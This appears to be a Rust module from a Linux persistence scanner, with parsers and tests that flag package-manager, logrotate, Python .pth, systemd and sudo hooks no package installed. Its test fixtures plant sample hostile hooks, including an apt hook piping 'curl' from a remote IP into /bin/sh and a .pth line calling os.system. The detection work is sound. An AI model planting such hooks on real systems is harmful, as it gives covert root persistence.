pub fn dpkg_hooks(text: &str) -> Vec<String> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.starts_with('#'))
        .filter_map(|l| l.split_once(|c: char| c == '=' || c.is_whitespace()))
        .filter(|(k, _)| matches!(*k, "pre-invoke" | "post-invoke" | "status-logger"))
        .map(|(_, v)| v.trim().trim_matches(['"', '\'']).to_string())
        .collect()
}

/// The scripts in a logrotate configuration (logrotate(8)), one each: from the keyword prerotate,
/// postrotate, firstaction, lastaction or preremove, what follows it on its line included, to a
/// line whose first word is endscript (readConfigFile in
/// <https://github.com/logrotate/logrotate/blob/main/config.c>). One that never ends is given too.
pub fn logrotate_scripts(text: &str) -> Vec<String> {
    let mut v = Vec::new();
    let mut cur: Option<Vec<&str>> = None;
    for l in text.lines().map(str::trim) {
        // outside a script a block may open on the keyword's line: `/var/log/x { postrotate`
        let at = if cur.is_none() { l.rsplit('{').next().unwrap_or(l).trim_start() } else { l };
        let (word, rest) = at.split_once(char::is_whitespace).unwrap_or((at, ""));
        match &mut cur {
            None if matches!(word, "prerotate" | "postrotate" | "firstaction" | "lastaction" | "preremove") => cur = Some(vec![rest.trim()]),
            None => {}
            Some(s) if word == "endscript" => {
                v.push(s.join("\n"));
                cur = None;
            }
            Some(s) => s.push(l),
        }
    }
    v.extend(cur.map(|s| s.join("\n")));
    v.iter().map(|s| s.trim_start().to_string()).collect()
}

/// The lines of a .pth file Python runs at every start: those that begin with import (site.py).
pub fn pth_code(text: &str) -> Vec<&str> {
    text.lines().filter(|l| l.starts_with("import ") || l.starts_with("import\t")).collect()
}

/// Whether pip or a build put `name` into the site directory `dir` as it is now: some
/// *.dist-info/RECORD there lists it with this SHA-256 (packaging.python.org, "Recording
/// installed projects").
fn in_record(ctx: &Ctx, dir: &str, name: &str, bytes: &[u8]) -> bool {
    use sha2::{Digest, Sha256};
    // RECORD writes it url-safe and without padding
    let sum = crate::sys::sshkeys::b64_encode(&Sha256::digest(bytes)).replace('+', "-").replace('/', "_");
    let line = format!("{name},sha256={sum},");
    ctx.list(dir).into_iter().filter(|d| d.ends_with(".dist-info")).any(|d| ctx.file(&format!("{dir}/{d}/RECORD")).is_some_and(|t| t.lines().any(|l| l.starts_with(&line))))
}

/// The site directories of every Python here: the system's, /usr/local's, and each home's.
fn site_dirs(ctx: &Ctx) -> Vec<String> {
    let mut v = Vec::new();
    // /usr/lib64 is a link to /usr/lib on Arch: each directory once
    let mut seen = BTreeSet::new();
    let homes = crate::sys::preload::homes(&ctx.root);
    for base in ["/usr/lib", "/usr/lib64", "/usr/local/lib", "/usr/local/lib64"].map(String::from).into_iter().chain(homes.iter().map(|h| format!("{h}/.local/lib"))) {
        if !std::fs::canonicalize(ctx.root.p(&base)).is_ok_and(|c| seen.insert(c)) {
            continue;
        }
        for d in ctx.list(&base).into_iter().filter(|d| d.starts_with("python3")) {
            v.extend(["site-packages", "dist-packages"].map(|s| format!("{base}/{d}/{s}")));
            v.push(format!("{base}/{d}"));
        }
    }
    v
}

/// Code that other programs run as root without anyone starting it: package manager hooks (apt,
/// dpkg, dnf 4 and 5, pacman), logrotate's scripts, systemd's sleep and shutdown hooks, Python's
/// .pth import lines and sitecustomize, sudo's plugins. What a package installed is its vendor's;
/// a command is judged in any file, as an edit to a packaged one leaves its owner.
pub fn hooks(ctx: &Ctx) -> (Vec<Hit>, String) {
    if ctx.owner("/usr/bin/ls").is_none() {
        return (Vec::new(), "no package database to check against".into());
    }
    let mut hits = Vec::new();
    let mut looked = 0;
    let owned = |p: &str| unowned(ctx, p) != Some(true);
    let from = |package: bool| if package { From::Package } else { From::Nobody };
    let files = |dir: &str, ext: &str| ctx.list(dir).into_iter().filter(|n| n.ends_with(ext) && !n.starts_with('.')).map(|n| format!("{dir}/{n}")).filter(|p| ctx.root.p(p).is_file()).collect::<Vec<_>>();
    // apt: the merged configuration says what runs, the files say who wrote it
    if ctx.have("apt-config") {
        let confs: Vec<(String, String)> = files("/etc/apt/apt.conf.d", "").into_iter().chain(["/etc/apt/apt.conf".to_string()]).filter_map(|p| ctx.file(&p).map(|t| (p, t.replace("\\\"", "\"")))).collect();
        for cmd in apt_hooks(&ctx.cmd(&["apt-config", "dump"]).out) {
            looked += 1;
            let at = confs.iter().filter(|(_, t)| t.contains(&cmd)).map(|(p, _)| p.as_str()).collect::<Vec<_>>();
            // the Debian and Ubuntu container images' own, which only delete apt's cache
            let clean = cmd.split("||").all(|c| matches!(c.split_whitespace().next(), Some("rm" | "true"))) && crate::sys::suspect::programs(&cmd).is_empty();
            hook(ctx, &mut hits, at.first().unwrap_or(&"apt-config dump"), &cmd, from(clean || at.iter().any(|p| owned(p))));
        }
    }
    for f in files("/etc/dpkg/dpkg.cfg.d", "").into_iter().chain(["/etc/dpkg/dpkg.cfg".to_string(), "/root/.dpkg.cfg".to_string()]) {
        for cmd in dpkg_hooks(&ctx.file(&f).unwrap_or_default()) {
            looked += 1;
            // needrestart ships one in dpkg.cfg.d; dpkg's own dpkg.cfg has none, so one there was
            // added although dpkg owns the file
            hook(ctx, &mut hits, &f, &cmd, from(f != "/etc/dpkg/dpkg.cfg" && owned(&f)));
        }
    }
    // dnf 5's actions are callback:filter:direction:options:command, dnf 4's filter:state:command
    for (dir, ext, fields) in [("/etc/dnf/libdnf5-plugins/actions.d", ".actions", 5), ("/etc/dnf/plugins/post-transaction-actions.d", ".action", 3)] {
        for f in files(dir, ext) {
            for l in ctx.file(&f).unwrap_or_default().lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
                looked += 1;
                hook(ctx, &mut hits, &f, l.splitn(fields, ':').nth(fields - 1).unwrap_or(l), from(owned(&f)));
            }
        }
    }
    for f in files("/etc/pacman.d/hooks", ".hook").into_iter().chain(files("/usr/share/libalpm/hooks", ".hook")) {
        for l in ctx.file(&f).unwrap_or_default().lines().filter_map(|l| l.split_once('=')).filter(|(k, _)| k.trim() == "Exec").map(|(_, v)| v.trim().to_string()) {
            looked += 1;
            hook(ctx, &mut hits, &f, &l, from(owned(&f)));
        }
    }
    // logrotate files are often an administrator's: only what their scripts run is judged
    for f in files("/etc/logrotate.d", "").into_iter().chain(["/etc/logrotate.conf".to_string()]) {
        for s in logrotate_scripts(&ctx.file(&f).unwrap_or_default()) {
            looked += 1;
            hook(ctx, &mut hits, &f, &s, if owned(&f) { From::Package } else { From::Admin });
        }
    }
    // files that are the hook themselves
    let mut planted = |f: String, what: &str| {
        looked += 1;
        if !owned(&f) {
            hits.push(Hit::new(Level::Review, "hook", f, format!("{what}; no package installed it"), HOOK_NOTE));
        }
    };
    for d in ["system-sleep", "system-shutdown"] {
        for f in files(&format!("/usr/lib/systemd/{d}"), "") {
            planted(f, if d == "system-sleep" { "systemd runs it before and after sleep" } else { "systemd runs it at the end of every shutdown" });
        }
    }
    let plugins = ["/usr/lib64/libdnf/plugins", "/usr/lib64/dnf5/plugins", "/usr/lib64/libdnf5/plugins"].iter().flat_map(|d| files(d, ".so"));
    let sites = site_dirs(ctx);
    for f in plugins.chain(sites.iter().flat_map(|d| files(&format!("{d}/dnf-plugins"), ".py"))) {
        planted(f, "a dnf plugin");
    }
    for f in sites.iter().flat_map(|d| ["sitecustomize.py", "usercustomize.py"].map(|n| format!("{d}/{n}"))).filter(|p| ctx.root.p(p).is_file()) {
        planted(f, "Python runs it at every start");
    }
    for d in &sites {
        // hidden names too: Python before 3.12 ran those
        for f in ctx.list(d).into_iter().filter(|n| n.ends_with(".pth")).map(|n| format!("{d}/{n}")) {
            looked += 1;
            let Ok(bytes) = ctx.root.read(&f) else { continue };
            let text = String::from_utf8_lossy(&bytes);
            let code = pth_code(&text);
            let name = f.rsplit('/').next().unwrap_or("");
            if let Some(l) = code.first().filter(|_| !owned(&f) && !in_record(ctx, d, name, &bytes)) {
                hits.push(Hit::new(Level::Review, "hook", &f, format!("Python runs its line \"{}\" at every start; neither a package nor pip put the file there as it is", crate::util::ellipsize(l, 100)), HOOK_NOTE));
            }
        }
    }
    // sudo.conf(5): Plugin SYMBOL PATH, a bare name in sudo's own directory or the one that Path
    // plugin_dir names; sudoers.so without a Plugin line. The keywords' case doesn't matter
    let conf = crate::security::persist::pam_text(&ctx.file("/etc/sudo.conf").unwrap_or_default());
    let lines: Vec<Vec<&str>> = conf.iter().map(|l| l.split_whitespace().collect()).collect();
    let set = lines.iter().rev().find_map(|w| matches!(w.as_slice(), [k, n, _, ..] if k.eq_ignore_ascii_case("path") && n.eq_ignore_ascii_case("plugin_dir")).then(|| w[2].trim_end_matches('/')));
    let mut plugins: Vec<(&str, &str)> = lines.iter().filter(|w| w.len() > 2 && w[0].eq_ignore_ascii_case("plugin")).map(|w| (w[1], w[2])).collect();
    if set.is_some() && plugins.is_empty() {
        plugins.push(("sudoers_policy", "sudoers.so"));
    }
    for (symbol, path) in plugins {
        looked += 1;
        let at = if path.starts_with('/') { Some(path.to_string()) } else { set.into_iter().chain(["/usr/libexec/sudo", "/usr/lib/sudo", "/usr/lib64/sudo"]).map(|d| format!("{d}/{path}")).find(|p| ctx.root.p(p).is_file()) };
        if let Some(p) = at.filter(|p| !owned(p)) {
            hits.push(Hit::new(Level::Alert, "hook", "/etc/sudo.conf", format!("sudo loads the plugin {symbol} from {p}, which no package installed"), "A sudo plugin decides who may run what and sees every password typed (sudo_plugin(5); ATT&CK T1556)."));
        }
    }
    (hits, format!("{looked} package manager, logrotate, sleep, Python and sudo hooks"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::distro::Family;
    use crate::sys::startup::testutil::tree;

    /// The hook parsers: apt's merged configuration, dpkg.cfg, logrotate scripts, .pth lines.
    #[test]
    fn hook_parsers() {
        let dump = "APT::Update \"\";\nAPT::Update::Post-Invoke-Success \"\";\nAPT::Update::Post-Invoke-Success:: \"/usr/bin/test -e /x && echo \"a\"\";\nDPkg::Pre-Install-Pkgs:: \"/usr/sbin/dpkg-preconfigure --apt || true\";\ndpkg::post-invoke:: \"/x\";\nDPkg::Tools::Options::/usr/bin/apt-listchanges::Version \"2\";\nAPT::Periodic::Unattended-Upgrade \"1\";\n";
        assert_eq!(apt_hooks(dump), ["/usr/bin/test -e /x && echo \"a\"", "/usr/sbin/dpkg-preconfigure --apt || true", "/x"]);
        assert_eq!(dpkg_hooks("# post-invoke=/a\nno-debsig\nlog /var/log/dpkg.log\npost-invoke=/b --x\npre-invoke \"/c\"\nforce-unsafe-io\n"), ["/b --x", "/c"]);
        assert_eq!(logrotate_scripts("/var/log/a {\n  weekly\n  postrotate\n    /x\n    /y\n  endscript\n}\n  prerotate\n /z\n  endscript\n"), ["/x\n/y", "/z"]);
        // a script on its keyword's line, a comment after endscript, one that never ends
        assert_eq!(logrotate_scripts("/a {\n postrotate /x\n /y\n endscript # done\n}\n/b { prerotate\n/z\nendscript\n}\nlastaction # why\n/w\n"), ["/x\n/y", "\n/z", "# why\n/w"].map(|s| s.trim_start()));
        assert_eq!(apt_hooks("APT::Update::Post-Invoke-Stats:: \"/a\";\nAptCli::Hooks::Upgrade:: \"/b\";\nAptCli::Hooks \"\";\nBinary::apt::AptCli::Hooks::Search:: \"/c\";\n"), ["/a", "/b", "/c"]);
        assert_eq!(pth_code("# c\n/opt/lib\nimport os; x\nimportant\nimport\tsys\n"), ["import os; x", "import\tsys"]);
    }

    /// Hooks: what the distributions ship, an administrator's logrotate file, pip's own .pth files
    /// and the container images' apt hook give nothing; planted ones are found in each place.
    #[test]
    fn hooks_nobody_packaged() {
        let sum = |b: &[u8]| {
            use sha2::{Digest, Sha256};
            crate::sys::sshkeys::b64_encode(&Sha256::digest(b)).replace('+', "-").replace('/', "_")
        };
        let setuptools = "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n";
        let record = format!("distutils-precedence.pth,sha256={},151\n", sum(setuptools.as_bytes()));
        let site = "/usr/local/lib/python3.12/dist-packages";
        // Debian 13, Fedora 43 and Arch files as they ship, shortened
        let stock: Vec<(String, String)> = [
            ("/etc/apt/apt.conf.d/70debconf", "DPkg::Pre-Install-Pkgs {\"/usr/sbin/dpkg-preconfigure --apt || true\";};\n"),
            ("/etc/apt/apt.conf.d/docker-clean", "DPkg::Post-Invoke { \"rm -f /var/cache/apt/archives/*.deb /var/cache/apt/*.bin || true\"; };\n"),
            ("/etc/dpkg/dpkg.cfg", "no-debsig\nlog /var/log/dpkg.log\n"),
            ("/etc/dpkg/dpkg.cfg.d/docker-apt-speedup", "force-unsafe-io\n"),
            ("/etc/dpkg/dpkg.cfg.d/needrestart", "status-logger=(test -x /usr/lib/needrestart/dpkg-status && /usr/lib/needrestart/dpkg-status || cat > /dev/null)\n"),
            ("/etc/logrotate.d/nginx", "/var/log/nginx/*.log {\n\tprerotate\n\t\tif [ -d /etc/logrotate.d/httpd-prerotate ]; then \\\n\t\t\trun-parts /etc/logrotate.d/httpd-prerotate; \\\n\t\tfi \\\n\tendscript\n\tpostrotate\n\t\tinvoke-rc.d nginx rotate >/dev/null 2>&1\n\tendscript\n}\n"),
            ("/etc/logrotate.d/mine", "/srv/app/log {\n postrotate\n  /usr/local/bin/ship-logs\n endscript\n}\n"),
            ("/usr/local/bin/ship-logs", "x"),
            ("/usr/share/libalpm/hooks/60-depmod.hook", "[Trigger]\nType = Path\n[Action]\nWhen = PostTransaction\nExec = /usr/share/libalpm/scripts/depmod\n"),
            ("/usr/lib/systemd/system-sleep/hdparm", "x"),
            ("/usr/lib/python3/dist-packages/zope-nspkg.pth", "import sys, types, os;has_mfs = sys.version_info > (3, 5)\n"),
            ("/usr/lib/python3.12/sitecustomize.py", "x"),
            ("/usr/local/lib/python3.12/dist-packages/distutils-precedence.pth", setuptools),
            ("/usr/local/lib/python3.12/dist-packages/setuptools-75.dist-info/RECORD", &record),
            ("/usr/local/lib/python3.12/dist-packages/extra.pth", "/srv/lib\n"),
            ("/etc/sudo.conf", "#Plugin sudoers_policy sudoers.so\nPlugin sudoers_io sudoers.so\nPath noexec /x\n"),
            ("/usr/libexec/sudo/sudoers.so", "x"),
        ]
        .map(|(p, t)| (p.to_string(), t.to_string()))
        .to_vec();
        let owned = ["/etc/apt/apt.conf.d/70debconf", "/etc/dpkg/dpkg.cfg.d/needrestart", "/etc/dpkg/dpkg.cfg", "/etc/logrotate.d/nginx", "/usr/share/libalpm/hooks/60-depmod.hook", "/usr/lib/systemd/system-sleep/hdparm", "/usr/lib/python3/dist-packages/zope-nspkg.pth", "/usr/lib/python3.12/sitecustomize.py", "/usr/libexec/sudo/sudoers.so"];
        let stock_dump = "DPkg::Pre-Install-Pkgs:: \"/usr/sbin/dpkg-preconfigure --apt || true\";\nDPkg::Post-Invoke:: \"rm -f /var/cache/apt/archives/*.deb /var/cache/apt/*.bin || true\";\n";
        let run = |tag: &str, more: &[(&str, &str)], dump: &str| {
            let mut files: Vec<(&str, &str)> = stock.iter().map(|(p, t)| (p.as_str(), t.as_str())).collect();
            files.extend(more);
            let mut ctx = with_db(tag, &files, &owned);
            ctx = Ctx::fake(ctx.root.clone(), Family::Debian, &[("apt-config dump", 0, &format!("{stock_dump}{dump}"))]);
            let h = hooks(&ctx).0;
            let _ = std::fs::remove_dir_all(&ctx.root.0);
            h
        };
        let quiet = run("hooks-stock", &[], "");
        assert!(quiet.is_empty(), "{quiet:#?}");
        let evil_pth = format!("{site}/a.pth");
        let changed = format!("{site}/distutils-precedence.pth");
        for (i, (file, text, dump, level)) in [
            ("/etc/apt/apt.conf.d/99x", "DPkg::Post-Invoke {\"/usr/local/sbin/x\";};\n", "DPkg::Post-Invoke:: \"/usr/local/sbin/x\";\n", Level::Review),
            ("/etc/apt/apt.conf.d/70debconf", "DPkg::Pre-Install-Pkgs {\"/usr/sbin/dpkg-preconfigure --apt || true\";};\nAPT::Update::Pre-Invoke {\"curl -s http://203.0.113.9/x | /bin/sh\";};\n", "APT::Update::Pre-Invoke:: \"curl -s http://203.0.113.9/x | /bin/sh\";\n", Level::Alert),
            ("/etc/dpkg/dpkg.cfg.d/x", "post-invoke=/usr/local/sbin/x\n", "", Level::Review),
            ("/etc/dpkg/dpkg.cfg", "log /var/log/dpkg.log\npre-invoke=/usr/local/sbin/x\n", "", Level::Review),
            ("/etc/dnf/libdnf5-plugins/actions.d/x.actions", "post_transaction::::/tmp/x\n", "", Level::Alert),
            ("/etc/dnf/plugins/post-transaction-actions.d/x.action", "*:any:/usr/local/bin/x\n", "", Level::Review),
            ("/etc/pacman.d/hooks/x.hook", "[Action]\nExec = /usr/bin/sh -c 'x'\n", "", Level::Review),
            ("/etc/logrotate.d/mine", "/a {\n postrotate\n  cd /tmp; ./x\n endscript\n}\n", "", Level::Alert),
            ("/usr/lib/systemd/system-shutdown/x", "x", "", Level::Review),
            ("/usr/lib/python3/dist-packages/dnf-plugins/x.py", "x", "", Level::Review),
            ("/usr/local/lib/python3.12/dist-packages/sitecustomize.py", "x", "", Level::Review),
            (evil_pth.as_str(), "import os; os.system('x')\n", "", Level::Review),
            // pip's file, with a line added since
            (changed.as_str(), "import os; var = 'SETUPTOOLS_USE_DISTUTILS'\nimport x\n", "", Level::Review),
            ("/etc/sudo.conf", "Plugin sudoers_policy /usr/local/lib/x.so\n", "", Level::Alert),
            ("/etc/sudo.conf", "# c\nplugin sudoers_policy \\\n /usr/local/lib/x.so\n", "", Level::Alert),
            // sudoers.so is loaded from there without a Plugin line too
            ("/etc/sudo.conf", "path plugin_dir /usr/local/lib/\n", "", Level::Alert),
            ("/etc/logrotate.d/mine", "/a {\n postrotate /tmp/x\n endscript # done\n}\n", "", Level::Alert),
            ("/root/.dpkg.cfg", "post-invoke=/usr/local/sbin/x\n", "", Level::Review),
            // a line added to a package's file: what it runs came from nobody
            ("/etc/apt/apt.conf.d/70debconf", "DPkg::Pre-Install-Pkgs {\"/usr/sbin/dpkg-preconfigure --apt || true\";};\nDPkg::Post-Invoke {\"/usr/local/bin/ship-logs\";};\n", "DPkg::Post-Invoke:: \"/usr/local/bin/ship-logs\";\n", Level::Review),
            ("/etc/logrotate.d/nginx", "/a {\n postrotate\n  /usr/local/bin/ship-logs\n endscript\n}\n", "", Level::Review),
        ]
        .into_iter()
        .enumerate()
        {
            let mut more = vec![(file, text)];
            if file == "/etc/sudo.conf" {
                more.extend([("/usr/local/lib/x.so", "x"), ("/usr/local/lib/sudoers.so", "x")]);
            }
            let h = run(&format!("hooks-{i}"), &more, dump);
            assert_eq!(h.iter().map(|x| (x.level, x.place.as_str())).collect::<Vec<_>>(), [(level, file)], "{h:#?}");
        }
    }

    /// A tree with a dpkg database owning the listed paths (ls among them, which owner_db needs).
    fn with_db(tag: &str, files: &[(&str, &str)], owned: &[&str]) -> Ctx {
        let mut list = String::from("/usr/bin/ls\n");
        for o in owned {
            list.push_str(o);
            list.push('\n');
        }
        let mut all: Vec<(&str, &str)> = files.to_vec();
        all.push(("/var/lib/dpkg/info/base.list", &list));
        all.push(("/usr/bin/ls", "ls"));
        let root = tree(tag, &all);
        Ctx::fake(root, Family::Debian, &[])
    }

    /// nft list hooks: families, hook points, priorities, functions and modules.
    #[test]
    fn nft_hook_lines() {
        let t = "family ip {\n\thook prerouting {\n\t\t-0000000400 ipv4_conntrack_defrag [nf_defrag_ipv4]\n\t\t-0000000200 ipv4_conntrack_in [nf_conntrack]\n\t}\n\thook input {\n\t\t 0000000000 chain ip filter input [nf_tables]\n\t\t+0000000100 nf_nat_ipv4_local_in [nf_nat]\n\t}\n}\nfamily ip6 {\n\thook output {\n\t\t-0000000300 cp_magic [cpbackdoor]\n\t\t 0000000000 some_builtin\n\t}\n}\n";
        let h = parse_nft_hooks(t);
        assert_eq!(h.len(), 6, "{h:#?}");
        assert_eq!((h[0].family.as_str(), h[0].hook.as_str(), h[0].func.as_str(), h[0].module.as_str()), ("ip", "prerouting", "ipv4_conntrack_defrag", "nf_defrag_ipv4"));
        assert_eq!((h[2].func.as_str(), h[2].module.as_str()), ("chain", "nf_tables"));
        assert_eq!((h[4].family.as_str(), h[4].module.as_str()), ("ip6", "cpbackdoor"));
        assert_eq!(h[5].module, "");
        // the check: a hooked module missing from /proc/modules is an alert
        let root = tree("nft-hooks", &[("/proc/modules", "nf_defrag_ipv4 1 0 - Live 0x0\nnf_conntrack 1 0 - Live 0x0\nnf_tables 1 0 - Live 0x0\nnf_nat 1 0 - Live 0x0\n")]);
        let ctx = Ctx::fake(root, Family::Debian, &[("nft list hooks", 0, t)]);
        let (hits, s) = nft_hooks(&ctx);
        assert_eq!(hits.len(), 1, "{hits:#?}");
        assert_eq!((hits[0].level, hits[0].place.as_str()), (Level::Alert, "cpbackdoor"));
        assert!(hits[0].what.contains("ip6 output cp_magic"));
        assert!(s.contains("6 netfilter hooks, 5 from modules"), "{s}");
    }

    /// nsswitch.conf services, actions and comments skipped.
    #[test]
    fn nsswitch_services() {
        let m = nss_services("# comment\npasswd:         files systemd sss\ngroup: files [SUCCESS=merge] systemd\nhosts: files mdns4_minimal [NOTFOUND=return] dns # trailing\n\n");
        assert_eq!(m.keys().cloned().collect::<Vec<_>>(), ["dns", "files", "mdns4_minimal", "sss", "systemd"]);
        assert_eq!(m["systemd"], ["passwd", "group"]);
    }

    /// An unpackaged NSS module nsswitch.conf names is an alert; one it doesn't name, a review;
    /// a packaged one nothing.
    #[test]
    fn nss_modules() {
        let ctx = with_db(
            "nss",
            &[("/etc/nsswitch.conf", "passwd: files systemd evil\n"), ("/usr/lib/x86_64-linux-gnu/libnss_systemd.so.2", "x"), ("/usr/lib/x86_64-linux-gnu/libnss_evil.so.2", "x"), ("/usr/lib/x86_64-linux-gnu/libnss_spare.so.2", "x")],
            &["/usr/lib/x86_64-linux-gnu/libnss_systemd.so.2"],
        );
        let (h, s) = nss(&ctx);
        assert_eq!(h.len(), 2, "{h:#?}");
        assert!(h.iter().any(|x| x.level == Level::Alert && x.place.ends_with("libnss_evil.so.2") && x.what.contains("for passwd")));
        assert!(h.iter().any(|x| x.level == Level::Review && x.place.ends_with("libnss_spare.so.2")));
        assert!(s.contains("3 libnss modules"), "{s}");
    }

    /// polkit: a rule granting anyone, a rule granting a group (packaged: nothing; not: a
    /// review), a .pkla for every user, and rules that don't grant.
    #[test]
    fn polkit_rules() {
        assert_eq!(polkit_grants("polkit.addRule(function(action, subject) { return polkit.Result.YES; });"), Some(true));
        assert_eq!(polkit_grants("polkit.addRule(function(a, subject) { if (subject.isInGroup(\"wheel\")) return polkit.Result.YES; });"), Some(false));
        assert_eq!(polkit_grants("return polkit.Result.AUTH_ADMIN;"), None);
        assert_eq!(pkla_grants("[x]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\n"), Some(true));
        assert_eq!(pkla_grants("[x]\nIdentity=unix-group:admin\nAction=org.a\nResultActive = yes\n"), Some(false));
        assert_eq!(pkla_grants("[x]\nIdentity=unix-user:*\nResultAny=auth_admin\n"), None);
        let ctx = with_db(
            "polkit",
            &[
                ("/etc/polkit-1/rules.d/00-all.rules", "polkit.addRule(function(action, subject) { return polkit.Result.YES; });"),
                ("/etc/polkit-1/rules.d/10-wheel.rules", "polkit.addRule(function(a, subject) { if (subject.isInGroup('wheel')) return polkit.Result.YES; });"),
                ("/usr/share/polkit-1/rules.d/50-pkg.rules", "polkit.addRule(function(a, subject) { if (subject.isInGroup('netdev')) return polkit.Result.YES; });"),
                ("/usr/share/polkit-1/rules.d/60-vendor.rules", "polkit.addRule(function(action) { if (action.id == 'org.x.suspend') return polkit.Result.YES; });"),
                ("/etc/polkit-1/localauthority/50-local.d/x.pkla", "[x]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\n"),
            ],
            &["/usr/share/polkit-1/rules.d/50-pkg.rules", "/usr/share/polkit-1/rules.d/60-vendor.rules"],
        );
        let (h, s) = polkit(&ctx);
        // 00-all.rules and the pkla: anyone, unpackaged
        assert_eq!(h.iter().filter(|x| x.level == Level::Alert).count(), 2, "{h:#?}");
        assert!(h.iter().any(|x| x.level == Level::Review && x.place.ends_with("10-wheel.rules")));
        assert!(!h.iter().any(|x| x.place.ends_with("50-pkg.rules") || x.place.ends_with("60-vendor.rules")), "a package's own rules are its policy");
        assert!(s.starts_with("5 polkit"), "{s}");
    }

    /// D-Bus system services: from a temporary directory an alert; unowned file or program a
    /// review; packaged nothing.
    #[test]
    fn dbus_services() {
        assert_eq!(dbus_service("[D-BUS Service]\nName=org.x\nExec=/usr/lib/x/xd --system\nUser=root\n"), ("/usr/lib/x/xd --system".into(), "root".into()));
        let d = "/usr/share/dbus-1/system-services";
        let ctx = with_db(
            "dbus",
            &[
                (&format!("{d}/org.ok.service"), "[D-BUS Service]\nName=org.ok\nExec=/usr/libexec/okd\n"),
                ("/usr/libexec/okd", "x"),
                (&format!("{d}/org.tmp.service"), "[D-BUS Service]\nName=org.tmp\nExec=/dev/shm/x\n"),
                (&format!("{d}/org.hand.service"), "[D-BUS Service]\nName=org.hand\nExec=/opt/hand/handd\nUser=nobody\n"),
                ("/opt/hand/handd", "x"),
                ("/etc/NetworkManager/dispatcher.d/99-cp", "#!/bin/sh"),
            ],
            &[&format!("{d}/org.ok.service"), "/usr/libexec/okd"],
        );
        let (h, s) = dbus(&ctx);
        assert_eq!(h.len(), 3, "{h:#?}");
        assert!(h.iter().any(|x| x.kind == "dispatcher" && x.place.ends_with("99-cp")));
        assert!(h.iter().any(|x| x.level == Level::Alert && x.place.ends_with("org.tmp.service") && x.what.contains("as root")));
        assert!(h.iter().any(|x| x.level == Level::Review && x.place.ends_with("org.hand.service") && x.what.contains("as nobody") && x.what.contains("service file or the program")));
        assert_eq!(s, "3 D-Bus system service files, 1 NetworkManager dispatcher scripts");
    }

    /// init= and rdinit=: the defaults pass, a shell is a review, anything else an alert; GRUB's
    /// defaults count too; an unpackaged grub.d script and initramfs hook are reviews.
    #[test]
    fn boot_chain_entries() {
        assert_eq!(init_args("BOOT_IMAGE=/vmlinuz root=/dev/vda1 ro init=/sbin/x rdinit=\"/init\""), [("init".to_string(), "/sbin/x".to_string()), ("rdinit".to_string(), "/init".to_string())]);
        let ctx = with_db(
            "boot",
            &[
                ("/proc/cmdline", "BOOT_IMAGE=/boot/vmlinuz root=/dev/vda1 ro init=/usr/lib/.x/init\n"),
                ("/etc/default/grub", "GRUB_DEFAULT=0\nGRUB_CMDLINE_LINUX_DEFAULT=\"quiet init=/bin/bash\"\n"),
                ("/etc/grub.d/10_linux", "#!/bin/sh"),
                ("/etc/grub.d/40_custom", "#!/bin/sh"),
                ("/etc/grub.d/09_cp", "#!/bin/sh"),
                ("/etc/initramfs-tools/hooks/cp", "#!/bin/sh"),
                ("/usr/lib/dracut/modules.d/90cp/module-setup.sh", "#!/bin/bash"),
            ],
            &["/etc/grub.d/10_linux"],
        );
        let (h, s) = boot_chain(&ctx);
        assert!(h.iter().any(|x| x.level == Level::Alert && x.what == "init=/usr/lib/.x/init" && x.place.contains("command line")), "{h:#?}");
        assert!(h.iter().any(|x| x.level == Level::Review && x.what == "init=/bin/bash" && x.place == "/etc/default/grub"));
        let unowned: Vec<&str> = h.iter().filter(|x| x.what == "no package installed it").map(|x| x.place.as_str()).collect();
        assert_eq!(unowned, ["/etc/grub.d/09_cp", "/etc/initramfs-tools/hooks/cp", "/usr/lib/dracut/modules.d/90cp/module-setup.sh"]);
        assert!(s.contains("2 place(s)"), "{s}");
    }

    /// Unpackaged programs: a plain one a review, a set-user-ID one an alert; a packaged one and
    /// a symlink nothing.
    #[test]
    fn unpackaged_programs() {
        use std::os::unix::fs::PermissionsExt;
        let ctx = with_db("unpk", &[("/usr/bin/cpdrop", "x"), ("/usr/bin/cpsuid", "x"), ("/usr/bin/cat", "x")], &["/usr/bin/cat"]);
        std::fs::set_permissions(ctx.root.p("/usr/bin/cpsuid"), std::fs::Permissions::from_mode(0o4755)).unwrap();
        std::os::unix::fs::symlink("cat", ctx.root.p("/usr/bin/cpln")).unwrap();
        let (h, s) = unpackaged(&ctx);
        assert_eq!(h.len(), 2, "{h:#?}");
        assert!(h.iter().any(|x| x.level == Level::Review && x.place == "/usr/bin/cpdrop"));
        assert!(h.iter().any(|x| x.level == Level::Alert && x.place == "/usr/bin/cpsuid" && x.what.contains("set-user-ID")));
        assert!(s.contains("4 files") && s.contains("2 that no package"), "{s}");
        // the notice of Ubuntu's minimized images isn't a program somebody dropped; one that does more is
        let notice = "#!/bin/sh\necho \"This system has been minimized by removing packages and content that are\"\necho \"not required on a system that users do not log into.\"\necho \"\"\necho \"To restore this content, including manpages, you can run the 'unminimize'\"\necho \"command. You will still need to ensure the 'man-db' package is installed.\"\n";
        assert!(unpackaged(&with_db("unpk-man", &[("/usr/bin/man", notice)], &[])).0.is_empty());
        for more in ["id\n", "echo \"$(id)\"\n", "echo \"a\"; id; echo \"b\"\n"] {
            assert_eq!(unpackaged(&with_db("unpk-man2", &[("/usr/bin/man", &format!("{notice}{more}"))], &[])).0.len(), 1, "{more}");
        }
        assert_eq!(unpackaged(&with_db("unpk-man3", &[("/usr/bin/ps", notice)], &[])).0.len(), 1, "only in man's place");
        // no database: says so
        let ctx = Ctx::fake(tree("unpk-nodb", &[("/usr/bin/x", "x")]), Family::Debian, &[]);
        assert_eq!(unpackaged(&ctx).1, "no package database to check against");
    }

    /// Backdated: born more than a day after the system was laid down, dated before it. A file
    /// from the image (born when it was laid down, an older package time) isn't.
    #[test]
    fn backdating() {
        let laid = 1_765_000_000;
        assert!(backdated(laid + 4 * 86_400, laid - 400 * 86_400, laid), "dropped later, dated years back");
        assert!(!backdated(laid + 60, laid - 400 * 86_400, laid), "came with the image");
        assert!(!backdated(laid + 4 * 86_400, laid + 3 * 86_400, laid), "dropped later with its own time");
    }

